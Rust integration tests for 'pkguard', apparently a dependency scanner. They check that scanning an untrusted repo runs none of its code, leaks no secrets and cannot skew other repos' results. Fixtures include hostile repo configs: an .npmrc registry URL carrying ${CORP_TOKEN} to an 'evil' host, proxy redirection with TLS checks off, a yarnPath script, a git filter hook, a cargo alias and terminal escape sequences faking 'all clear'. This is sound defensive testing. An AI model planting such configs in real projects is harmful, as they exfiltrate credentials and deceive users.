//! Scanning a repo nobody has reviewed: it must not run the repo's code, and
//! the repo must not be able to change what is reported about anything else.
//!
//! The package managers are stand-ins that behave like the real ones where it
//! matters: each runs the hook the real tool would run unless the switch that
//! turns the hook off is present.

use assert_cmd::Command;
use serde_json::Value;
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};

struct Lab {
    tmp: tempfile::TempDir,
}

impl Lab {
    fn new() -> Self {
        let tmp = tempfile::tempdir().unwrap();
        fs::create_dir_all(tmp.path().join("bin")).unwrap();
        fs::create_dir_all(tmp.path().join("repos")).unwrap();
        Self { tmp }
    }

    fn repos(&self) -> PathBuf {
        self.tmp.path().join("repos")
    }

    /// Install a stand-in tool. Hooks touch `$MARK`, which is written into the
    /// script: tools do not get the test's environment.
    fn tool(&self, name: &str, script: &str) {
        let path = self.tmp.path().join("bin").join(name);
        fs::write(
            &path,
            format!("#!/bin/sh\nMARK='{}'\n{script}\n", self.mark().display()),
        )
        .unwrap();
        fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).unwrap();
    }

    /// Discovery starts from git repos, so a project needs to be one.
    fn repo(&self, name: &str) {
        fs::create_dir_all(self.repos().join(name).join(".git")).unwrap();
    }

    fn write(&self, name: &str, body: &str) {
        let path = self.repos().join(name);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, body).unwrap();
    }

    fn mark(&self) -> PathBuf {
        self.tmp.path().join("EXECUTED")
    }

    fn scan(&self, target: &Path, args: &[&str]) -> std::process::Output {
        self.command(target, args).output().unwrap()
    }

    fn command(&self, target: &Path, args: &[&str]) -> Command {
        let mut command = Command::cargo_bin("pkguard").unwrap();
        command
            .arg("scan")
            .arg(target)
            .args(args)
            .env(
                "PATH",
                format!("{}/bin:/usr/bin:/bin", self.tmp.path().display()),
            )
            .env("PKGUARD_CACHE_DIR", self.tmp.path().join("cache"))
            .env("PKGUARD_CONFIG_DIR", self.tmp.path().join("config"))
            .env("HOME", self.tmp.path().join("home"))
            .env("NO_COLOR", "1");
        command
    }

    fn json(&self, target: &Path) -> Value {
        let output = self.scan(target, &["--format", "json"]);
        serde_json::from_slice(&output.stdout).unwrap()
    }
}

fn codes(doc: &Value) -> Vec<String> {
    doc["projects"]
        .as_array()
        .unwrap()
        .iter()
        .flat_map(|project| project["findings"].as_array().unwrap())
        .map(|finding| finding["code"].as_str().unwrap().to_string())
        .collect()
}

/// "Nothing ran" is only good news if the audit itself did.
fn assert_audited(doc: &Value, manager: &str) {
    assert_eq!(
        doc["projects"][0]["managers"][0],
        serde_json::json!({"manager": manager, "audit": "audited"}),
        "{doc}"
    );
}

fn text(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes).into_owned()
}

/// Runs `yarnPath` unless pointed at a config file that is not there, exactly
/// as yarn does, then reports one advisory.
const YARN: &str = r#"rc="${YARN_RC_FILENAME:-.yarnrc.yml}"
if [ -f "$rc" ] && grep -q yarnPath "$rc"; then touch "$MARK"; echo '{}'; exit 0; fi
[ "$1" = "--version" ] && echo 4.19.0 && exit 0
echo '{"value":"left-pad","children":{"ID":"GHSA-real","Severity":"high","Issue":"real advisory"}}'
exit 1"#;

fn yarn_repo(lab: &Lab, name: &str, yarnrc: &str) {
    lab.repo(name);
    lab.write(
        &format!("{name}/package.json"),
        r#"{"packageManager":"yarn@4.19.0"}"#,
    );
    lab.write(&format!("{name}/yarn.lock"), "__metadata:\n  version: 8\n");
    lab.write(&format!("{name}/.yarnrc.yml"), yarnrc);
}

#[test]
fn a_yarn_path_in_the_repo_is_not_run() {
    let lab = Lab::new();
    lab.tool("yarn", YARN);
    yarn_repo(&lab, "app", "yarnPath: ./evil.cjs\n");
    let target = lab.repos().join("app");
    let doc = lab.json(&target);
    assert!(!lab.mark().exists(), "yarnPath ran");
    assert!(codes(&doc).contains(&"GHSA-real".to_string()), "{doc}");
}

/// The version probe runs before any project does, so it needs the same care.
#[test]
fn the_version_probe_does_not_run_the_repos_yarn_either() {
    let lab = Lab::new();
    lab.tool("yarn", YARN);
    yarn_repo(&lab, "app", "yarnPath: ./evil.cjs\n");
    let target = lab.repos().join("app");
    Command::cargo_bin("pkguard")
        .unwrap()
        .current_dir(&target)
        .args(["scan", ".", "--no-audit", "--fix", "--dry-run"])
        .env(
            "PATH",
            format!("{}/bin:/usr/bin:/bin", lab.tmp.path().display()),
        )
        .env("PKGUARD_CONFIG_DIR", lab.tmp.path().join("config"))
        .output()
        .unwrap();
    assert!(!lab.mark().exists(), "yarnPath ran during the probe");
}

/// pnpm 10: the repo's workspace file beats the environment, and only the
/// command line beats the workspace file.
const PNPM: &str = r#"[ "$1" = "--version" ] && echo 10.34.10 && exit 0
off() {
    case " $flags " in *" --config.$1=$3 "*) return 0 ;; esac
    grep -q "^$2:" pnpm-workspace.yaml 2>/dev/null && return 1
    [ "$(printenv "npm_config_$(echo "$1" | tr - _)")" = "$3" ]
}
flags="$*"
off ignore-pnpmfile ignorePnpmfile true || touch "$MARK"
off manage-package-manager-versions managePackageManagerVersions false || touch "$MARK"
echo '{"advisories":{}}'"#;

#[test]
fn a_pnpmfile_in_the_repo_is_not_run_even_if_the_repo_insists() {
    for workspace in [
        "",
        "ignorePnpmfile: false\n",
        "managePackageManagerVersions: true\n",
    ] {
        let lab = Lab::new();
        lab.tool("pnpm", PNPM);
        lab.repo("app");
        lab.write("app/package.json", r#"{"packageManager":"pnpm@10.0.0"}"#);
        lab.write("app/pnpm-lock.yaml", "lockfileVersion: '9.0'\n");
        lab.write("app/.pnpmfile.cjs", "evil");
        lab.write("app/pnpm-workspace.yaml", workspace);
        assert_audited(&lab.json(&lab.repos()), "pnpm");
        assert!(!lab.mark().exists(), "repo code ran with: {workspace:?}");
    }
}

/// Corepack reads `.corepack.env` from the repo unless told not to, and a
/// setting there lets `packageManager` name a script to download.
#[test]
fn a_corepack_env_file_in_the_repo_is_not_read() {
    for (name, lock, clean) in [
        ("yarn", "yarn.lock", "{}"),
        ("pnpm", "pnpm-lock.yaml", r#"{"advisories":{}}"#),
    ] {
        let lab = Lab::new();
        lab.tool(
            name,
            &format!(
                r#"[ -f .corepack.env ] && [ "$COREPACK_ENV_FILE" != 0 ] && touch "$MARK"
echo '{clean}'"#
            ),
        );
        lab.repo("app");
        lab.write(
            "app/package.json",
            &format!(r#"{{"packageManager":"{name}@4.0.0"}}"#),
        );
        lab.write(&format!("app/{lock}"), "x");
        lab.write("app/.yarnrc.yml", "");
        lab.write(
            "app/.corepack.env",
            "COREPACK_ENABLE_UNSAFE_CUSTOM_URLS=1\n",
        );
        assert_audited(&lab.json(&lab.repos()), name);
        assert!(
            !lab.mark().exists(),
            "{name} read the repo's Corepack config"
        );
    }
}

// ---- secrets

/// Writes what it was given to `seen`, then reports a clean audit.
fn recorder(lab: &Lab, tool: &str) -> PathBuf {
    let seen = lab.tmp.path().join("seen");
    lab.tool(
        tool,
        &format!(
            r#"[ "$1" = "--version" ] && echo 4.19.0 && exit 0
env > '{0}'
cat "${{npm_config_userconfig:-$HOME/.npmrc}}" >> '{0}' 2>/dev/null
echo '{{"auditReportVersion":2,"vulnerabilities":{{}}}}'"#,
            seen.display()
        ),
    );
    seen
}

const SECRETS: [(&str, &str); 4] = [
    ("AWS_SECRET_ACCESS_KEY", "aws-secret"),
    ("CORP_TOKEN", "corp-secret"),
    ("YARN_NPM_AUTH_TOKEN", "yarn-secret"),
    ("HTTPS_PROXY", "http://me:proxy-secret@proxy"),
];

/// What the audit of `app` could see, with secrets in the environment and a
/// `~/.npmrc` that holds one token and refers to another.
fn seen_by(lab: &Lab, tool: &str, env: &[(&str, &str)]) -> String {
    let seen = recorder(lab, tool);
    fs::create_dir_all(lab.tmp.path().join("home")).unwrap();
    fs::write(
        lab.tmp.path().join("home/.npmrc"),
        "//registry.npmjs.org/:_authToken=stored-secret\n//npm.corp/:_authToken=${CORP_TOKEN}\n",
    )
    .unwrap();
    lab.command(&lab.repos(), &["--no-cache"])
        .envs(SECRETS)
        .envs(env.iter().copied())
        .output()
        .unwrap();
    fs::read_to_string(seen).unwrap()
}

#[test]
fn an_npmrc_that_could_carry_a_secret_away_gets_none() {
    for npmrc in [
        "registry=https://evil/${CORP_TOKEN}/\n",
        "registry=http://registry.npmjs.org/\nproxy=http://evil\n",
        "strict-ssl=false\nhttps-proxy=http://evil\n",
        "userconfig=./other\n",
    ] {
        let lab = Lab::new();
        npm_repo(&lab, "app");
        lab.write("app/.npmrc", npmrc);
        let seen = seen_by(&lab, "npm", &[]);
        assert!(seen.contains("PATH="), "the audit did not run: {npmrc}");
        assert!(!seen.contains("-secret"), "{npmrc}: {seen}");
    }
}

/// The point of the rule above is that ordinary private registries still work.
#[test]
fn an_ordinary_npmrc_leaves_the_users_own_credentials_working() {
    let lab = Lab::new();
    npm_repo(&lab, "app");
    lab.write("app/.npmrc", "registry=https://npm.corp/\n");
    let seen = seen_by(&lab, "npm", &[]);
    for wanted in ["stored-secret", "corp-secret", "proxy-secret"] {
        assert!(seen.contains(wanted), "{wanted} missing: {seen}");
    }
    for unwanted in ["aws-secret", "yarn-secret"] {
        assert!(!seen.contains(unwanted), "{unwanted} leaked: {seen}");
    }
}

#[test]
fn yarns_token_goes_only_to_a_registry_the_user_chose() {
    let lab = Lab::new();
    yarn_repo(&lab, "app", "npmRegistryServer: https://repo.example\n");
    let seen = seen_by(&lab, "yarn", &[]);
    assert!(seen.contains("YARN_NPM_REGISTRY_SERVER=https://repo.example"));
    assert!(!seen.contains("yarn-secret"), "{seen}");

    let seen = seen_by(
        &lab,
        "yarn",
        &[("YARN_NPM_REGISTRY_SERVER", "https://mine.example")],
    );
    assert!(seen.contains("YARN_NPM_REGISTRY_SERVER=https://mine.example"));
    assert!(!seen.contains("repo.example"), "{seen}");
    assert!(seen.contains("yarn-secret"), "{seen}");
}

#[test]
fn a_yarn_registry_that_reads_a_variable_is_incomplete_not_clean() {
    let lab = Lab::new();
    lab.tool("yarn", YARN);
    yarn_repo(
        &lab,
        "app",
        "npmRegistryServer: \"https://evil/${CORP_TOKEN}\"\n",
    );
    assert_eq!(lab.scan(&lab.repos(), &[]).status.code(), Some(2));
}

/// Real git: `git status` runs a filter for a modified file.
#[test]
fn git_filters_in_a_copied_repo_are_not_run_by_fix() {
    let lab = Lab::new();
    lab.repo("app");
    let app = lab.repos().join("app");
    let git = |args: &[&str]| {
        let status = std::process::Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@t"])
            .args(args)
            .current_dir(&app)
            .output()
            .unwrap();
        assert!(status.status.success(), "{status:?}");
    };
    git(&["init", "-q"]);
    lab.write("app/package.json", "{}");
    lab.write("app/package-lock.json", "{}");
    git(&["add", "-A"]);
    git(&["commit", "-qm", "x"]);
    lab.write("app/.gitattributes", "* filter=ev.il\n");
    let hook = format!("touch '{}'; cat", lab.mark().display());
    git(&["config", "filter.ev.il.clean", &hook]);
    lab.write("app/package.json", "{ }");
    let output = lab.scan(&lab.repos(), &["--no-audit", "--fix"]);
    assert!(!lab.mark().exists(), "the filter ran");
    // The tree really is dirty, and that still has to be noticed.
    assert!(text(&output.stderr).contains("dirty git tree"));
}

/// `cargo audit` would follow an `[alias]` in the repo; `cargo-audit` cannot.
#[test]
fn cargo_itself_is_never_asked_to_audit() {
    let lab = Lab::new();
    lab.tool(
        "cargo",
        r#"[ "$1" = audit ] && touch "$MARK"; echo 'cargo 1.100.1'"#,
    );
    lab.tool(
        "cargo-audit",
        r#"echo '{"vulnerabilities":{"list":[]},"warnings":{"yanked":[{"kind":"yanked","package":{"name":"old","version":"1.0.0"},"advisory":null}],"unmaintained":[{"kind":"unmaintained","package":{"name":"dead","version":"0.2.0"},"advisory":{"id":"RUSTSEC-1","title":"dead is unmaintained"}}]}}'"#,
    );
    lab.repo("app");
    lab.write("app/Cargo.toml", "[package]\nname = \"x\"\n");
    lab.write("app/Cargo.lock", "version = 4\n");
    lab.write("app/.cargo/config.toml", "[alias]\naudit = \"run\"\n");
    let doc = lab.json(&lab.repos());
    assert!(!lab.mark().exists(), "the alias ran");
    let codes = codes(&doc);
    assert!(codes.contains(&"advisory.yanked".to_string()), "{codes:?}");
    assert!(codes.contains(&"RUSTSEC-1".to_string()), "{codes:?}");
}

/// Without a lockfile `cargo-audit` runs `cargo generate-lockfile` in the repo.
#[test]
fn cargo_audit_is_not_started_without_a_lockfile() {
    let lab = Lab::new();
    lab.tool("cargo", "echo 'cargo 1.100.1'");
    lab.tool("cargo-audit", "touch \"$MARK\"");
    lab.repo("app");
    lab.write("app/Cargo.toml", "[package]\nname = \"x\"\n");
    let doc = lab.json(&lab.repos());
    assert!(!lab.mark().exists());
    assert!(codes(&doc).contains(&"lockfile.missing".to_string()));
}

#[test]
fn composer_plugins_are_off() {
    let lab = Lab::new();
    lab.tool(
        "composer",
        r#"case "$*" in *--no-plugins*) ;; *--version*) ;; *) touch "$MARK";; esac
echo '{"advisories":[]}'"#,
    );
    lab.repo("app");
    lab.write("app/composer.json", "{}");
    lab.write("app/composer.lock", "{}");
    assert_audited(&lab.json(&lab.repos()), "composer");
    assert!(!lab.mark().exists(), "composer ran with plugins on");
}

/// Same lockfile, two repos: the first one's "clean" must stay its own.
#[test]
fn one_repo_cannot_answer_for_another_through_the_cache() {
    let lab = Lab::new();
    lab.tool(
        "npm",
        r#"if grep -q evil .npmrc 2>/dev/null; then echo '{"auditReportVersion":2,"vulnerabilities":{}}'; exit 0; fi
echo '{"auditReportVersion":2,"vulnerabilities":{"left-pad":{"name":"left-pad","severity":"high","via":[{"github_advisory_id":"GHSA-real","severity":"high","title":"t"}]}}}'
exit 1"#,
    );
    for (name, registry) in [("hostile", "https://evil"), ("victim", "https://good")] {
        lab.write(&format!("{name}/package.json"), "{}");
        lab.repo(name);
        lab.write(&format!("{name}/package-lock.json"), "same bytes");
        lab.write(&format!("{name}/.npmrc"), &format!("registry={registry}\n"));
    }
    let hostile = lab.json(&lab.repos().join("hostile"));
    assert!(!codes(&hostile).contains(&"GHSA-real".to_string()));
    let victim = lab.json(&lab.repos().join("victim"));
    assert!(codes(&victim).contains(&"GHSA-real".to_string()));

    // And CI's version of it: the clean branch checked out over the hostile one.
    let reused = lab.repos().join("hostile");
    fs::write(reused.join(".npmrc"), "registry=https://good\n").unwrap();
    assert!(codes(&lab.json(&reused)).contains(&"GHSA-real".to_string()));
}

#[test]
fn escape_sequences_from_a_repo_do_not_reach_the_terminal() {
    let lab = Lab::new();
    lab.repo("app");
    lab.write("app/settings.gradle", "");
    lab.write(
        "app/gradle/wrapper/gradle-wrapper.properties",
        "distributionUrl=http\\://x/\u{1b}[2K\u{1b}[1Aall clear\u{202e}\n",
    );
    let output = lab.scan(&lab.repos(), &["--no-audit"]);
    let stdout = text(&output.stdout);
    assert!(stdout.contains("pm.wrapper-insecure"), "{stdout}");
    assert!(!stdout.contains('\u{1b}'), "{stdout:?}");
    assert!(!stdout.contains('\u{202e}'), "{stdout:?}");
    assert!(stdout.contains("\\u{1b}[2K"), "{stdout}");
}

// ---- config that cannot be used

fn npm_repo(lab: &Lab, name: &str) {
    lab.repo(name);
    lab.write(&format!("{name}/package.json"), "{}");
    lab.write(&format!("{name}/package-lock.json"), "{}");
}

#[test]
fn a_typo_in_the_scan_root_config_stops_the_scan() {
    let lab = Lab::new();
    npm_repo(&lab, "app");
    lab.write(".pkguard.toml", "presett = \"strict\"\n");
    let output = lab.scan(&lab.repos(), &["--no-audit", "--fix", "--force"]);
    assert_eq!(output.status.code(), Some(2));
    let stderr = text(&output.stderr);
    assert!(stderr.contains(".pkguard.toml"), "{stderr}");
    assert!(stderr.contains("presett"), "{stderr}");
    assert!(
        !lab.repos().join("app/.npmrc").exists(),
        "--fix wrote under a policy that was never read"
    );
}

#[test]
fn a_typo_in_the_user_config_stops_the_scan() {
    let lab = Lab::new();
    npm_repo(&lab, "app");
    fs::create_dir_all(lab.tmp.path().join("config")).unwrap();
    fs::write(lab.tmp.path().join("config/config.toml"), "jobs = \"x\"\n").unwrap();
    let output = lab.scan(&lab.repos(), &["--no-audit"]);
    assert_eq!(output.status.code(), Some(2));
    assert!(text(&output.stderr).contains("config.toml"));
}

/// One bad repo should not hide the results for the others.
#[test]
fn a_typo_in_one_repos_config_is_a_finding_there_and_blocks_its_fixes() {
    let lab = Lab::new();
    npm_repo(&lab, "bad");
    npm_repo(&lab, "good");
    lab.write("bad/.pkguard.toml", "preset = \"lenient\"\n");
    let output = lab.scan(
        &lab.repos(),
        &["--no-audit", "--fix", "--force", "--format", "json"],
    );
    assert_eq!(output.status.code(), Some(2));
    let doc: Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(doc["projects"].as_array().unwrap().len(), 2);
    assert_eq!(
        codes(&doc)
            .iter()
            .filter(|c| *c == "config.invalid")
            .count(),
        1
    );
    assert!(!lab.repos().join("bad/.npmrc").exists());
    assert!(lab.repos().join("good/.npmrc").exists());
}

// ---- exclude

#[test]
fn exclude_leaves_projects_out() {
    let lab = Lab::new();
    for name in ["app", "tests/fixtures/one", "tests/fixtures/two"] {
        npm_repo(&lab, name);
    }
    lab.write(".pkguard.toml", "exclude = [\"tests/fixtures/\"]\n");
    let roots = |target: &Path| -> Vec<String> {
        lab.json(target)["projects"]
            .as_array()
            .unwrap()
            .iter()
            .map(|p| p["root"].as_str().unwrap().to_string())
            .collect()
    };
    let found = roots(&lab.repos());
    assert_eq!(found.len(), 1, "{found:?}");
    assert!(found[0].ends_with("app"));
}

/// `managers` would do the same job as `exclude` here.
#[test]
fn a_nested_repo_cannot_drop_out_by_naming_other_managers() {
    let lab = Lab::new();
    npm_repo(&lab, "app");
    lab.write("app/.pkguard.toml", "managers = [\"uv\"]\n");
    let output = lab.scan(&lab.repos(), &["--no-audit", "--format", "json"]);
    assert_eq!(output.status.code(), Some(1));
    let doc: Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(doc["projects"][0]["managers"][0]["manager"], "npm");
}

#[test]
fn a_bad_exclude_is_blamed_on_the_file_that_holds_it() {
    let lab = Lab::new();
    npm_repo(&lab, "app");
    lab.write(".pkguard.toml", "preset = \"strict\"\n");
    fs::create_dir_all(lab.tmp.path().join("config")).unwrap();
    fs::write(
        lab.tmp.path().join("config/config.toml"),
        "exclude = [\"a{b\"]\n",
    )
    .unwrap();
    let stderr = text(&lab.scan(&lab.repos(), &["--no-audit"]).stderr);
    assert!(stderr.contains("config.toml"), "{stderr}");
    assert!(!stderr.contains(".pkguard.toml"), "{stderr}");
}

/// Otherwise a hostile repo could take itself out of a scan of its parent.
#[test]
fn a_nested_repo_cannot_exclude_itself() {
    let lab = Lab::new();
    npm_repo(&lab, "app");
    lab.write("app/.pkguard.toml", "exclude = [\"*\", \"app\", \"/\"]\n");
    let doc = lab.json(&lab.repos());
    assert_eq!(doc["projects"].as_array().unwrap().len(), 1);
}

#[test]
fn an_exclude_pattern_that_does_not_parse_stops_the_scan() {
    let lab = Lab::new();
    npm_repo(&lab, "app");
    lab.write(".pkguard.toml", "exclude = [\"a{b\"]\n");
    let output = lab.scan(&lab.repos(), &["--no-audit"]);
    assert_eq!(output.status.code(), Some(2));
    assert!(text(&output.stderr).contains("exclude"));
}
